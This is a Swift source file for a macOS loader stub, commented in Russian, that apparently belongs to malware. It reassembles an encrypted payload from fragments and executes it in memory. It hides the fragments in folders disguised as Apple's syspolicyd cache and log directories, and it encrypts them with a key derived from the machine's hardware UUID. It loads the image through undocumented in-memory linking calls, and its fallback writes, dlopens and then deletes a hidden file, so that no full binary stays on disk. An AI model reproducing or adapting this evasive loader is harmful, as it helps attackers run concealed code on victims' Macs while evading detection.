import Foundation
import CryptoKit
import IOKit
import Darwin

/// Тонкий стаб: без собственной логики. Читает зашифрованные куски, расшифровывает,
/// склеивает образ в память, линкует его и вызывает точку входа payload.
/// На диске целого бинаря нет — только этот стаб и фрагменты.

private let salt = "visor-frag-v1"
private let base = "libcache"
private let systemDirs = [
    "/usr/local/lib",
    "/usr/local/share",
    "/Library/Application Support",
    "/var/db",
]

private func directories() -> [String] {
    if geteuid() == 0 { return systemDirs }
    let home = NSHomeDirectory()
    return [
        home + "/Library/Application Support/com.apple.syspolicyd/cache",
        home + "/Library/Caches/com.apple.syspolicyd",
        home + "/Library/Logs/com.apple.syspolicyd",
        home + "/Library/Application Support/com.apple.syspolicyd/support",
    ]
}

private func hardwareUUID() -> String {
    let service = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("IOPlatformExpertDevice"))
    guard service != 0 else { return "unknown" }
    defer { IOObjectRelease(service) }
    let property = IORegistryEntryCreateCFProperty(service, "IOPlatformUUID" as CFString, kCFAllocatorDefault, 0)
    return (property?.takeRetainedValue() as? String)?.uppercased() ?? "unknown"
}

private func key() -> SymmetricKey {
    var material = Data(hardwareUUID().utf8)
    material.append(Data(salt.utf8))
    return SymmetricKey(data: Data(SHA256.hash(data: material)))
}

private func chunkPath(_ index: Int) -> String {
    let dirs = directories()
    return dirs[index % dirs.count] + "/" + base + "-" + String(format: "%04d", index)
}

private func loadImage() -> Data? {
    let symmetricKey = key()
    var image = Data()
    var index = 0
    while true {
        guard let blob = FileManager.default.contents(atPath: chunkPath(index)), blob.count > 28 else { break }
        let nonce = blob.prefix(12)
        let rest = blob.dropFirst(12)
        let ciphertext = rest.dropLast(16)
        let tag = rest.suffix(16)
        guard let box = try? AES.GCM.SealedBox(nonce: AES.GCM.Nonce(data: nonce), ciphertext: ciphertext, tag: tag),
              let plain = try? AES.GCM.open(box, using: symmetricKey) else { break }
        image.append(plain)
        index += 1
    }
    return image.isEmpty ? nil : image
}

@_silgen_name("NSCreateObjectFileImageFromMemory")
private func createImage(_ address: UnsafeRawPointer, _ size: Int, _ image: UnsafeMutablePointer<OpaquePointer?>) -> Int32
@_silgen_name("NSLinkModule")
private func linkModule(_ image: OpaquePointer, _ name: UnsafePointer<CChar>, _ options: UInt32) -> OpaquePointer?
@_silgen_name("NSLookupSymbolInModule")
private func lookupSymbol(_ module: OpaquePointer, _ name: UnsafePointer<CChar>) -> OpaquePointer?
@_silgen_name("NSAddressOfSymbol")
private func addressOfSymbol(_ symbol: OpaquePointer) -> UnsafeRawPointer?

private func dbg(_ m: String) { FileHandle.standardError.write(("dbg:" + m + "\n").data(using:.utf8)!) }

private func fail(_ message: String) -> Never {
    FileHandle.standardError.write(("payload: " + message + "\n").data(using: .utf8)!)
    exit(3)
}

guard let loaded = loadImage() else { fail("fragments not found or corrupted") }

dbg("loaded \(loaded.count)")
let page = Int(getpagesize())
let mapped = (loaded.count + page - 1) / page * page
guard let raw = mmap(nil, mapped, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0), raw != MAP_FAILED else {
    fail("mmap")
}
loaded.copyBytes(to: raw.assumingMemoryBound(to: UInt8.self), count: loaded.count)
pthread_jit_write_protect_np(0)
loaded.copyBytes(to: raw.assumingMemoryBound(to: UInt8.self), count: loaded.count)
pthread_jit_write_protect_np(1)
_ = mprotect(raw, mapped, PROT_READ | PROT_EXEC)

dbg("copied")
typealias Entry = @convention(c) () -> Void

var objectFile: OpaquePointer?
let created = createImage(raw, loaded.count, &objectFile)
dbg("created rc=\(created)")
let linked = (created == 0 && objectFile != nil)
    ? "payload".withCString { linkModule(objectFile!, $0, (1 | 4 | 16)) } : nil
let symbol = (linked != nil)
    ? "_visor_entry".withCString { lookupSymbol(linked!, $0) } : nil
let address = symbol != nil ? addressOfSymbol(symbol!) : nil

if let address = address {
    unsafeBitCast(address, to: Entry.self)()
} else {
    dbg("fallback dlopen")
    let cache = NSHomeDirectory() + "/Library/Caches/com.apple.syspolicyd"
    try? FileManager.default.createDirectory(atPath: cache, withIntermediateDirectories: true)
    let path = cache + "/.loader-\(getpid())"
    guard (try? loaded.write(to: URL(fileURLWithPath: path))) != nil else { fail("fallback write") }
    guard let handle = dlopen(path, RTLD_NOW) else { fail("dlopen \(String(cString: dlerror()))") }
    unlink(path)
    guard let symbol = dlsym(handle, "visor_entry") else { fail("dlsym") }
    unsafeBitCast(symbol, to: Entry.self)()
}
